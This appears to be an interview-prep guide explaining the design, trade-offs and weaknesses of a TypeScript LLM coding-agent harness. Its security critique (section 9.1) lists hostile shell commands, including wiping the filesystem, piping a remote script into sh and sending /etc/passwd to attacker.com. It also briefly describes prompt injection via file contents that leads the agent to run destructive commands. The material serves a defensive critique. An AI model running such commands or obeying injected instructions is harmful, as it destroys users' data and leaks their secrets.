**A:** It's a stateless, pure function that takes all dependencies as parameters. This makes it trivially testable — the unit test creates a mock provider with pre-programmed responses and verifies the loop's behavior. A class would work too, but would add unnecessary complexity for what is fundamentally a single-purpose algorithm. If I needed pause/resume or step-by-step debugging, I'd switch to a class or generator-based approach.

## AI-Specific Questions

### Q13: "How does the LLM 'know' about the tools?"
**A:** We send tool definitions (name, description, JSON Schema parameters) alongside every API call. The LLM reads these definitions as part of its input and has been trained to produce structured tool call output when a tool would help answer the query. It doesn't "know" about tools permanently — we tell it every single time.

### Q14: "Why temperature 0?"
**A:** Temperature controls randomness in token sampling. At 0, the model always picks the most probable token, giving deterministic output. For a coding agent, consistency is more important than creativity. You want the same command to produce the same result. Higher temperatures (0.7+) are better for creative writing but would introduce non-determinism in code generation.

### Q15: "What's the difference between your `generate()` and `stream()` methods?"
**A:** `generate()` returns the complete response in a single `Promise<LLMResponse>`. `stream()` returns an `AsyncIterable<StreamChunk>` that yields partial responses as they're generated. Both produce the same final result, but streaming provides real-time feedback and lower time-to-first-token. The agent loop uses `stream()` exclusively. `generate()` exists for simpler use cases or environments that don't support streaming.

## "Why Did You Do It This Way?" Questions

### Q16: "Why did you separate Agent and AgentLoop?"
**A:** Separation of concerns. The Agent manages lifecycle (conversation ownership, prompt loading, tool registration). The AgentLoop is a pure algorithm (call LLM, check tools, execute, repeat). This separation makes the loop testable without any Agent setup. It also means you could use the loop in a different context (web server, different UI) without the Agent's CLI-oriented assumptions.

### Q17: "Why do you regenerate project context every turn in chat mode?"
**A:** Looking at the code (line 133 in Agent.ts), `discoverProject()` is called every turn but the system prompt is only loaded on the first turn. The project discovery happens every time because the project root finding is fast and the result could theoretically change if the user navigates directories. However, since the system prompt is only set once, the context isn't actually refreshed — this is arguably a minor inconsistency that could be optimized.

### Q18: "Why `Promise.all` for tool execution instead of sequential?"
**A:** Performance. If the LLM requests 5 file reads, parallel execution completes in the time of the slowest read, not the sum of all reads. The downside is no ordering guarantee, but tool calls within a single LLM turn are typically independent. If ordering matters, the LLM would make them in separate turns.

## Trade-off Questions

### Q19: "What are the trade-offs of full-context memory vs. summarization?"
**A:** Full-context (what this project does) is simple and loses no information. But it's expensive — token cost grows linearly with conversation length, and eventually exceeds the context window. Summarization is more complex but keeps costs bounded. The trade-off is information loss — summaries may drop details the model needs later. A hybrid (recent messages verbatim + older messages summarized) balances both.

### Q20: "Trade-offs of monolithic system prompt vs. composable modules?"
**A:** Monolithic is simpler and easier to reason about — one file, one mental model. But it doesn't scale: when you have 50 tools, the prompt becomes unwieldy. Composable modules let each tool contribute its own documentation, but add complexity in assembly order, priority, and debugging. For this project's 8 tools, monolithic is fine.

---

# Part 9 — Honest Critique and Improvements

## 9.1 Security: Unrestricted Tool Execution

**Problem:** `run_shell_command` can execute anything: `rm -rf /`, `curl malicious-site | sh`, `cat /etc/passwd | curl attacker.com`. There's zero sandboxing or confirmation.

**Impact:** A prompt injection attack (malicious content in a file the agent reads) could trick the agent into running destructive commands.

**Fix:** 
1. Add a user confirmation step before executing shell commands and file writes
2. Run tools inside a Docker container or nsjail sandbox
3. Maintain an allowlist of safe commands
4. Block network access from the tool execution environment

## 9.2 No Context Window Management

**Problem:** The conversation grows unboundedly. After ~30 turns in chat mode, you'll exceed the context window limit and the API call fails with an error.

**Impact:** Long conversations crash unexpectedly.

**Fix:**
1. Track approximate token count after each turn
2. When approaching the limit, summarize older messages
3. Always keep the system prompt and last N messages intact
4. Consider implementing a sliding window with retrieval

## 9.3 Code Duplication Between Providers

**Problem:** `OpenAIProvider` and `OpenAICompatibleProvider` share nearly identical `mapMessages()` and `mapTools()` methods — about 80 lines of duplicated code.

**Fix:** Extract a base class `BaseOpenAIProvider` with the shared mapping logic, and have both providers extend it:
```typescript
class BaseOpenAIProvider implements LLMProvider {
  protected mapMessages(...) { ... }
  protected mapTools(...) { ... }
}
class OpenAIProvider extends BaseOpenAIProvider { ... }
class OpenAICompatibleProvider extends BaseOpenAIProvider { ... }
```

## 9.4 Incomplete `zodToJsonSchema` Conversion

**Problem:** The conversion handles `ZodObject`, `ZodString`, `ZodNumber`, `ZodBoolean`, `ZodArray`, `ZodOptional`, and `ZodEnum`. It doesn't handle `ZodUnion`, `ZodIntersection`, `ZodLiteral`, `ZodRecord`, `ZodTuple`, `ZodNullable`, `ZodDefault`, etc.

**Impact:** Adding a tool with an unsupported schema type silently falls back to `{ type: "string" }`, producing incorrect JSON Schema.

**Fix:** Use the `zod-to-json-schema` library, which handles all Zod types correctly.

## 9.5 No Persistence

**Problem:** All conversation history is lost when the process exits. There's no way to resume a session.

**Fix:** Save conversation state to a JSON file or SQLite database after each turn. Load on startup if a session file exists.

## 9.6 Error-Swallowing in Project Discovery

**Problem:** Multiple `catch {}` blocks in `ProjectContext.ts` silently swallow errors:
```typescript
} catch {
  // Ignore read errors
}
```

**Impact:** If there's a permissions issue or a corrupted file, the user gets no feedback. The system prompt is missing context, and the agent is confused.

**Fix:** At minimum, log a warning. Better yet, distinguish between "file doesn't exist" (expected) and "permission denied" (unexpected).

## 9.7 No Token Counting or Cost Awareness

**Problem:** No tracking of how many tokens are being used or how much each request costs.

**Impact:** A user in chat mode might run up a $50 API bill without realizing it.

**Fix:** Track input/output tokens from API responses (OpenAI returns `usage.prompt_tokens` and `usage.completion_tokens`). Display running cost estimates.

## 9.8 `write_file` vs `create_file` Confusion

**Problem:** `write_file` is "overwrite an existing file" and `create_file` is "create a new file." But `write_file` actually creates files too (via `fs.writeFile`), and `create_file` would also overwrite if the file exists. The distinction is unclear.

**Fix:** Consider a single `write_file` tool that creates parent directories and handles both cases, with a `createOnly` flag to prevent accidental overwrites.

## 9.9 No `--no-stream` Implementation in the Agent Loop

**Problem:** The `--no-stream` flag doesn't actually prevent streaming at the API level. The agent loop always calls `provider.stream()`. The flag only controls whether text is displayed immediately or buffered until the iteration ends. The API still streams — the client just doesn't display it in real-time.

**Impact:** No actual bandwidth or performance benefit from `--no-stream`. It's purely cosmetic.

**Fix:** If `--no-stream`, call `provider.generate()` instead of `provider.stream()`. This would require changes to the agent loop to support both paths.

---

# Part 10 — Deep Dive: Key Data Structures Through Their Lifecycle

## 10.1 The `Message` Object Lifecycle

**Creation (system message):**
```typescript
// In Agent.loadSystemPrompt()
{ role: "system", content: "<2000+ chars of system prompt>" }
// Added to conversation via conversation.add()
```

**Creation (user message):**
```typescript
// In Agent.run() or Agent.chat()
{ role: "user", content: "Find all TypeScript files..." }
```

**Creation (assistant message with tool calls):**
```typescript
// In AgentLoop, after streaming completes
{
  role: "assistant",
  content: null,  // null because there's no text, only tool calls
  tool_calls: [{
    id: "call_abc123",
    type: "function",
    function: {
      name: "run_shell_command",
      arguments: '{"command":"find src -name \\"*.ts\\""}'
    }
  }]
}
```

**Creation (tool result):**
```typescript
// In AgentLoop, after tool execution
{
  role: "tool",
  tool_call_id: "call_abc123",  // Correlates with the tool_calls entry above
  name: "run_shell_command",
  content: "src/agent/Agent.ts\nsrc/agent/AgentLoop.ts\n..."
}
```

**Consumption:** Every message is consumed by `conversation.getAll()` → passed to `provider.stream()` → mapped to provider-specific format → sent as HTTP request body to the LLM API.

**Destruction:** When `conversation.clear()` is called (start of `run()`) or when the process exits.

## 10.2 The `StreamChunk` Object Lifecycle

**Creation:** Inside the provider's `stream()` method, from raw API response chunks:
```typescript
// OpenAIProvider.stream()
yield {
  text: choice.delta?.content || undefined,
  toolCallDeltas: choice.delta?.tool_calls?.map(tc => ({
    index: tc.index,
    id: tc.id,
    name: tc.function?.name,
    arguments: tc.function?.arguments,
  })),
  finishReason: choice.finish_reason,
};
```

**Consumption:** In `AgentLoop.runAgentLoop()`:
- `chunk.text` → appended to `accumulatedText` + emitted as `LoopEvent`
- `chunk.toolCallDeltas` → accumulated into `toolCallsAccumulated[]` by index

**Destruction:** After the `for await` loop exits, chunks are garbage collected. Only the accumulated text and tool calls survive.

## 10.3 The `ToolCall` Object Lifecycle

**Creation:** In `AgentLoop`, assembled from accumulated deltas:
```typescript
toolCalls.push({
  id: acc.id || `call_${acc.name}_${Date.now()}`,
  type: "function",
  function: { name: acc.name, arguments: acc.arguments },
});
```

**Transformation:**
1. Stored in the assistant message's `tool_calls` array
2. Arguments are `JSON.parse()`d during tool execution
3. Validated by Zod
4. Passed to `tool.execute(parsed.data)`

**Consumption:** The `tool_call_id` is used to create the corresponding tool result message, linking result to call.

**Destruction:** Lives as long as the conversation. Sent with every subsequent API call so the LLM can see its previous decisions.

---

# Part 11 — Mental Models at Progressive Depth

## 30-Second Explanation

> "I built a TypeScript CLI that turns LLMs into autonomous coding agents. You give it a task, it calls GPT-4 or Gemini, the model decides which tools to use — read files, write files, run commands — the harness executes those tools, feeds results back, and the model keeps iterating until the task is done. It's like a simplified version of Claude Code."

## 2-Minute Explanation

> "This is an AI agent harness — the infrastructure that turns a stateless LLM API into an autonomous system. The architecture has five layers: a CLI for user interaction, an Agent for orchestration, an AgentLoop for the core reasoning cycle, LLM providers for API abstraction, and a tool system for interacting with the file system.
>
> When you give it a task, the Agent loads a system prompt with project context — directory tree, README, config files — so the model understands your codebase. Then the agent loop starts: it sends the conversation to the LLM, streams back the response, checks if the model wants to call any tools, executes them concurrently, appends results to the conversation, and repeats. The loop stops when the model responds with just text (no tool calls) or hits a safety limit of 10 iterations.
>
> The provider abstraction lets me swap between OpenAI, Gemini, or local models without changing any agent logic. Tools are defined with Zod schemas, which gives me TypeScript type safety, runtime validation, and automatic JSON Schema generation for the LLM. Error handling includes exponential backoff for API failures and graceful tool error recovery."

## 5-Minute Explanation

> "Let me walk through the complete architecture and execution flow.
>
> **Architecture:** There are 8 source modules. The CLI parses args and creates the right provider — OpenAI, Gemini, or an OpenAI-compatible local model server. The Agent owns three things: a Conversation (in-memory message array), a ToolRegistry (Map of tool names to implementations), and the LLM provider. The AgentLoop is a pure function that takes these three dependencies and runs the reason-act-observe cycle.
>
> **Execution flow:** When you run `nano-agent "fix the bug"`, the CLI creates an OpenAI provider, then creates an Agent. The Agent discovers the project — walks up the directory tree looking for `.git` or `package.json` to find the root, generates a 2-level directory tree, loads README and config files. This context is injected into a markdown system prompt template. The conversation starts with [system_prompt, user_task].
>
> The agent loop enters iteration 1. It calls `provider.stream()`, which sends the full conversation plus 8 tool definitions to GPT-4. The response streams back as chunks — maybe the model decides to call `read_file` to inspect the buggy file. Tool call deltas are accumulated (because arguments arrive split across chunks), then assembled into complete ToolCall objects. The assistant message (with tool_calls) is added to the conversation. The tool is executed via the registry — Zod validates the arguments, then the actual `fs.readFile` runs. The result is added as a tool message.
>
> Iteration 2: the full conversation (now with the file contents) goes back to the LLM. Maybe it calls `write_file` with the fix. Same flow. Iteration 3: LLM calls `run_shell_command` to run tests. Iteration 4: tests pass, LLM responds with just text saying 'Done, here's what I changed.' No tool calls → loop exits.
>
> **Key design decisions:** Provider abstraction lets me swap LLMs. Zod gives type safety plus runtime validation. Tools are concurrent via `Promise.all`. Errors in tools become data (not exceptions) so the LLM can self-correct. Exponential backoff with jitter handles rate limits. The loop function is stateless and testable — unit tests use mock providers.
>
> **What I'd change for production:** Add sandboxing for shell commands, user confirmation for destructive operations, context window management with summarization, conversation persistence to a database, structured logging, token/cost tracking, and provider failover."

## 10-Minute Whiteboard Explanation

> *Draw this on the whiteboard:*

```
                    USER
                      │
                      ▼
              ┌───────────────┐
              │    CLI        │  Parse args, create provider,
              │   index.ts    │  create Agent, start REPL or
              └───────┬───────┘  one-shot mode
                      │
                      ▼
              ┌───────────────┐
              │    Agent      │  Owns: Conversation, ToolRegistry, Provider
              │   Agent.ts    │  Does: Load system prompt, project discovery
              └───────┬───────┘
                      │
                      ▼
         ┌────────────────────────┐
         │      Agent Loop        │◄──────────────────────┐
         │     AgentLoop.ts       │                       │
         └────────┬───────────────┘                       │
                  │                                       │
      ┌───────────┼───────────┐                          │
      ▼           ▼           ▼                          │
 ┌─────────┐ ┌────────┐ ┌──────────┐                    │
 │Provider │ │Registry│ │Conversa- │                    │
 │.stream()│ │.execute│ │tion.add()│                    │
 └────┬────┘ └───┬────┘ └──────────┘                    │
      │          │                                       │
      ▼          ▼                                       │
 ┌─────────┐ ┌────────┐                                 │
 │  LLM    │ │ Tool   │  (read_file, write_file,        │
 │  API    │ │Execute │   run_shell_command, ...)        │
 └─────────┘ └───┬────┘                                 │
                  │                                       │
                  └───────────────────────────────────────┘
                     Loop until: no tool calls OR max iterations
```

> **"Now let me trace the data flow."**
>
> *Arrow 1:* User types a task. CLI parses it, checks for API key, instantiates `OpenAIProvider` with the key.
>
> *Arrow 2:* CLI creates Agent. Agent constructor creates empty `Conversation`, empty `ToolRegistry`, registers 8 default tools by calling `registry.register()` for each. Tools are defined with Zod schemas. When registered, the Tool's `zodToJsonSchema()` is ready to convert to JSON Schema on demand.
>
> *Arrow 3:* `Agent.run()` calls `discoverProject()`. This walks up from CWD looking for `.git` markers, generates a directory tree, loads README/package.json/tsconfig. All this becomes the `ProjectContext`.
>
> *Arrow 4:* `loadSystemPrompt()` reads `coding.md`, replaces `{{DATE}}`, `{{CWD}}`, `{{PROJECT_ROOT}}`, `{{PROJECT_FILES}}`, `{{PROJECT_CONTEXT_FILES}}`. The system prompt now contains the model's instructions plus full project context.
>
> *Arrow 5:* Conversation gets: `[{system: prompt}, {user: task}]`. Now `runAgentLoop()` is called.
>
> *Arrow 6 — The Loop:*
> - Get `messages = conversation.getAll()` and `tools = registry.getDefinitions()`
> - Call `provider.stream(messages, tools, options)` — this goes to the LLM API
> - Inside the provider: map our `Message[]` to the API's format, map `ToolDefinition[]` to the API's tool format, create streaming request wrapped in `withRetry()` for resilience
> - Stream chunks back. For each chunk:
>   - If it has `text` → accumulate + emit event (user sees text appearing in real-time)
>   - If it has `toolCallDeltas` → accumulate by index (tool name, id, argument fragments)
> - Stream ends. Assemble complete `ToolCall[]` from accumulated deltas
> - Create assistant message: `{ role: "assistant", content: text, tool_calls: [...] }`
> - Add to conversation
> - If no tool calls → **break** (done!)
> - If tool calls exist → execute all concurrently with `Promise.all`:
>   - `JSON.parse` arguments
>   - `registry.execute(name, args)` → Zod validates → `tool.execute(validatedArgs)`
>   - Catch errors → error becomes the result string
> - Add tool result messages to conversation: `{ role: "tool", tool_call_id, name, content }`
> - **Loop back** to next iteration
>
> *Arrow 7:* If `iteration >= maxIterations` (default 10), throw error as safety valve.
>
> *The key insight:* The conversation array grows each iteration. The LLM sees its entire history — all previous tool calls and results — which gives it context for the next decision. This is how it maintains "memory" despite being stateless.
>
> *Three levels of error handling:*
> 1. `withRetry()` — exponential backoff for transient API errors (429, 5xx)
> 2. Try/catch around tool execution — errors become data for the LLM
> 3. CLI-level catch — unrecoverable errors reported to user

---

# Part 12 — Additional Diagrams

## Request Lifecycle (One Complete Iteration)

```
Time ──────────────────────────────────────────────────────────────────▸

Agent Loop          Provider              LLM API              Tools
   │                   │                    │                    │
   │ stream(msgs,tools)│                    │                    │
   │──────────────────▸│                    │                    │
   │                   │ HTTP POST (stream) │                    │
   │                   │───────────────────▸│                    │
   │                   │                    │ Generate tokens    │
   │                   │   chunk: text="The"│                    │
   │                   │◄───────────────────│                    │
   │ emit(text:"The")  │                    │                    │
   │◄──────────────────│                    │                    │
   │                   │   chunk: tc delta  │                    │
   │                   │◄───────────────────│                    │
   │ accumulate delta  │                    │                    │
   │◄──────────────────│                    │                    │
   │                   │   chunk: tc delta  │                    │
   │                   │◄───────────────────│                    │
   │ accumulate delta  │                    │                    │
   │◄──────────────────│                    │                    │
   │                   │   [DONE]           │                    │
   │                   │◄───────────────────│                    │
   │                   │                    │                    │
   │ Assemble ToolCalls│                    │                    │
   │ Add assistant msg │                    │                    │
   │ to conversation   │                    │                    │
   │                   │                    │                    │
   │ execute(name,args)│                    │                    │
   │─────────────────────────────────────────────────────────────▸
   │                   │                    │  Zod validate      │
   │                   │                    │  fs.readFile(...)   │
   │◄─────────────────────────────────────────────────────────────
   │ result: "file..."                                           │
   │                   │                    │                    │
   │ Add tool result   │                    │                    │
   │ to conversation   │                    │                    │
   │                   │                    │                    │
   │ ═══ NEXT ITERATION ════════════════════════════════════════ │
```

## Tool Calling Lifecycle (Detailed)

```
┌──────────────────────────────────────────────────────────────┐
│                    Tool Calling Lifecycle                      │
├──────────────────────────────────────────────────────────────┤
│                                                               │
│  1. DEFINITION PHASE (startup)                               │
│     Zod Schema ──▸ zodToJsonSchema() ──▸ JSON Schema         │
│     z.object({       { type:"object",                        │
│       path:            properties:{                           │
│         z.string()       path:{type:"string",                │
│     })                     description:"..."} } }            │
│                                                               │
│  2. REGISTRATION PHASE (startup)                             │
│     Tool ──▸ registry.register(tool) ──▸ Map<name, Tool>    │
│                                                               │
│  3. DECLARATION PHASE (each API call)                        │
│     registry.getDefinitions() ──▸ ToolDefinition[]           │
│     Sent alongside messages in every LLM API call            │
│                                                               │
│  4. INVOCATION PHASE (LLM response)                          │
│     LLM outputs: { function: { name, arguments(JSON str) } } │
│     Arrives as streaming deltas, accumulated by index         │
│                                                               │
│  5. EXECUTION PHASE (agent loop)                             │
│     JSON.parse(arguments) ──▸ raw object                     │
│     schema.safeParseAsync(raw) ──▸ validated, typed object   │
│     tool.execute(validated) ──▸ result string                │
│                                                               │
│  6. FEEDBACK PHASE (agent loop)                              │
│     { role:"tool", tool_call_id, name, content:result }      │
│     Added to conversation ──▸ sent to LLM in next iteration │
└──────────────────────────────────────────────────────────────┘
```

## Data Flow: From User Input to Final Output

```
"Find TypeScript files"
        │
        ▼
┌─────────────────────────────────────────────────────────────────────┐
│ Conversation State (grows over time)                                │
│                                                                     │
│ After init:                                                         │
│   [system_prompt, user_msg]                                        │
│                                                                     │
│ After iteration 1 (LLM calls run_shell_command):                   │
│   [system_prompt, user_msg, assistant(tool_calls), tool(result)]   │
│                                                                     │
│ After iteration 2 (LLM responds with text):                        │
│   [system_prompt, user_msg, assistant(tc), tool(result),           │
│    assistant("Here are the files: ...")]                           │
│                                                                     │
│ ▲ This entire array is sent to the LLM API on EVERY iteration ▲   │
└─────────────────────────────────────────────────────────────────────┘
        │
        ▼
"Here are the TypeScript files in src:
 - Agent.ts
 - AgentLoop.ts
 ..."
```

## Chat Mode vs. One-Shot Mode

```
ONE-SHOT MODE (agent.run)                 CHAT MODE (agent.chat)
──────────────────────────                ──────────────────────────
conversation.clear()                      if (conversation.empty)
conversation.add(system)                    conversation.add(system)
conversation.add(user)                    conversation.add(user)
runAgentLoop(...)                         runAgentLoop(...)
EXIT                                      WAIT FOR NEXT INPUT
                                          conversation.add(user2)
Fresh conversation each time              runAgentLoop(...)
                                          WAIT FOR NEXT INPUT
                                          ...
                                          Conversation grows across turns
```

---

> [!TIP]
> **Final Advice for the Interview:**
> 1. Start with the 30-second explanation, then drill deeper if asked
> 2. When asked "why?", frame your answer as "I considered X and Y, chose Y because..."
> 3. Proactively mention weaknesses before asked — it shows maturity
> 4. Always connect design decisions to trade-offs: simplicity vs. scalability, safety vs. flexibility
> 5. When asked about production, be specific: name actual technologies (Redis, Kubernetes, OpenTelemetry)
> 6. The most impressive thing you can say: "Here's what I'd do differently if I built it again"
